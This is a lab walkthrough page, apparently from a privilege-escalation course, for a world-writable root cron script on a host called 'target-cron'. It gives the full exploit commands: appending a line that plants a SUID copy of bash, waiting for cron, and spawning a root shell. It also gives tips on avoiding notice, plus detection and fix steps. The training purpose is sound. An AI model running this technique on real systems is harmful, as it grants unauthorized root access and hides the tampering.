# C02 · Station A — Writable Cron Script · ★☆☆☆

> **Chapter:** [[Chapter-02-Overview]] · **Next:** [[C02-Station-B-Writable-Sourced-Config]]
> **Host:** `hollow-backup-01` (`target-cron`) · **Target:** `/opt/maint/rotate.sh` (root cron script, mode `0777`)
> **The bug:** the script root's cron runs every minute is world-writable. Append a line, wait ≤60 s, root runs it.

This is the canonical SUID-bash cron primitive — plant, wait one tick, collect a root-owned SUID shell — that every later Station in this chapter reuses.

---

## 1. Exploit — do this first

```bash
labuser1@target-cron:~$ echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /opt/maint/rotate.sh
labuser1@target-cron:~$ sleep 65                       # root's cron fires rotate.sh on the next minute tick
labuser1@target-cron:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

| Token | What it does |
|---|---|
| `>>` | **append** — keeps the admin's original line so the backup still runs and nothing looks off. `>` would clobber it |
| `cp /bin/bash /tmp/rootbash` | root's cron runs this line, so the copy is **owned by root** |
| `chmod 6777` | setuid + setgid + `rwx` for all; the SUID bit makes the copy run as its owner (root) |
| `sleep 65` | cron ticks on the wall-clock minute; 65 s guarantees you cross one |
| `/tmp/rootbash -p` | run the SUID copy; `-p` keeps the inherited `euid=0` instead of dropping it |

---

## 2. How you find it

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-rotate
* * * * * root /opt/maint/rotate.sh
labuser1@target-cron:~$ ls -la /opt/maint/rotate.sh
-rwxrwxrwx 1 root root ... /opt/maint/rotate.sh
```

A system crontab line is `m h dom mon dow user command` — five `*` time fields (every minute) and a `user` field of `root`. The schedule file itself is root-owned `0644`, so follow **what it runs**, not the schedule. `ls -la` shows `rwxrwxrwx` = mode `0777`: the `rwx` for *other* means you (uid 1001) can write a file that uid 0 executes in under 60 s. That is the whole bug.

---

## 3. Why it works

cron runs `rotate.sh` as root on a timer and never re-checks the script's permissions or contents between ticks — so whatever you append becomes root's next action.

---

## 4. Pitfalls

- **Wait for the tick.** cron fires on the minute boundary; `sleep 65` crosses one. If the container's clock has drifted, give it two ticks.
- **`>` instead of `>>`.** A single `>` truncates the script — the exploit still fires, but a diff against a known-good copy screams. Append.
- **`/tmp/rootbash` with no `-p`.** You get a shell as labuser1 — bash drops `euid` to the real uid on startup unless you pass `-p`. It worked; you asked wrong.
- **Sticky `/tmp` + re-planting.** `/tmp` is `1777`, so once root owns `/tmp/rootbash` you can't `rm` it as labuser1 — delete from inside the root shell, and revert `rotate.sh` or it re-plants every tick.

---

## 5. Detect & fix

- **Detect:** any file a cron entry runs that is group- or other-writable — cross-reference the paths in `/etc/cron.d` / `/etc/crontab` against a world-writable file sweep. Full recipes (the `find … -perm -0002` cross-reference, auditd watches) live in [[Blue-Team-Playbook]].
- **Fix:** `chown root:root /opt/maint/rotate.sh && chmod 0755 /opt/maint/rotate.sh`, and keep cron-run scripts under a root-only path no service account can write. More in [[Blue-Team-Playbook]].

---

## 6. What you learned

- **A scheduled job is root's code on a timer.** The whole cron class reduces to: *what writable thing does this root job trust?* — the script (here), its sourced config ([[C02-Station-B-Writable-Sourced-Config]]), its drop dir ([[C02-Station-C-Writable-Drop-Dir]]), its `PATH` ([[C02-Station-D-Cron-PATH-Hijack]]), or its wildcard targets ([[C02-Station-E-Tar-Wildcard-Injection]]).
- **`chmod 6777` + `/tmp/rootbash -p` is the universal ending.** `6` = setuid+setgid, `777` = rwx for all; `-p` is mandatory because bash drops EUID on startup unless told not to.
- **UID vs EUID is the whole SUID story** — the kernel checks EUID, SUID raises it to the file's owner at exec. Deeper mechanics in [[SUID-Privesc-Reference]].

> Next: [[C02-Station-B-Writable-Sourced-Config]] · Related: [[Cron-Privesc-Reference]] · [[Blue-Team-Playbook]]
